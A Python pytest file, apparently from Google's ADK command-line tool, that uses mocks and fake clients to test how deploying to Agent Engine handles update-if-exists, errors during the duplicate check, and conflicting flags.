def test_to_agent_engine_update_if_exists_does_not_delete_preexisting_on_failure(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """When updating a pre-existing runtime resolved via update_if_exists fails, it is not deleted."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  existing_name = (
      "projects/my-gcp-project/locations/us-central1/reasoningEngines/111"
  )
  calls = _install_fake_runtimes_client(
      monkeypatch,
      existing=[_make_runtime_entry(existing_name)],
      update_error=RuntimeError("build failed"),
  )
  src_dir = agent_dir(False, False)

  with pytest.raises(RuntimeError, match="build failed"):
    cli_deploy.to_agent_engine(
        agent_folder=str(src_dir),
        temp_folder="tmp",
        project="my-gcp-project",
        region="us-central1",
        display_name="My Test Agent",
        adk_version="1.2.0",
        update_if_exists=True,
    )

  assert not calls["create"]
  assert not calls["delete"]


def test_to_agent_engine_proceeds_when_duplicate_check_list_raises(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """A failure in runtimes.list does not block deployment."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  calls = _install_fake_runtimes_client(
      monkeypatch,
      list_error=RuntimeError("IAM permission denied"),
  )
  src_dir = agent_dir(False, False)

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      project="my-gcp-project",
      region="us-central1",
      display_name="My Test Agent",
      adk_version="1.2.0",
  )

  assert len(calls["list"]) == 1
  assert len(calls["create"]) == 1
  assert len(calls["update"]) == 1


# pylint: enable=redefined-outer-name


def test_cli_deploy_agent_engine_update_if_exists_and_conflict(
    tmp_path: Path,
) -> None:
  """--update_if_exists forwards to to_agent_engine and conflicts with --agent_engine_id."""
  agent_path = tmp_path / "my_agent"
  agent_path.mkdir()
  runner = CliRunner()
  with mock.patch(
      "src.google.adk.cli.cli_deploy.to_agent_engine"
  ) as mock_to_agent_engine:
    ok_result = runner.invoke(
        cli_tools_click.main,
        ["deploy", "agent_engine", "--update_if_exists", str(agent_path)],
        catch_exceptions=False,
    )
    assert ok_result.exit_code == 0
    assert mock_to_agent_engine.call_args.kwargs["update_if_exists"]

  with mock.patch(
      "src.google.adk.cli.cli_deploy.to_agent_engine"
  ) as mock_to_agent_engine:
    bad_result = runner.invoke(
        cli_tools_click.main,
        [
            "deploy",
            "agent_engine",
            "--agent_engine_id=123",
            "--update_if_exists",
            str(agent_path),
        ],
    )
    assert bad_result.exit_code != 0
    assert (
        "Do not pass both --agent_engine_id and --update_if_exists."
        in bad_result.output
    )
    mock_to_agent_engine.assert_not_called()
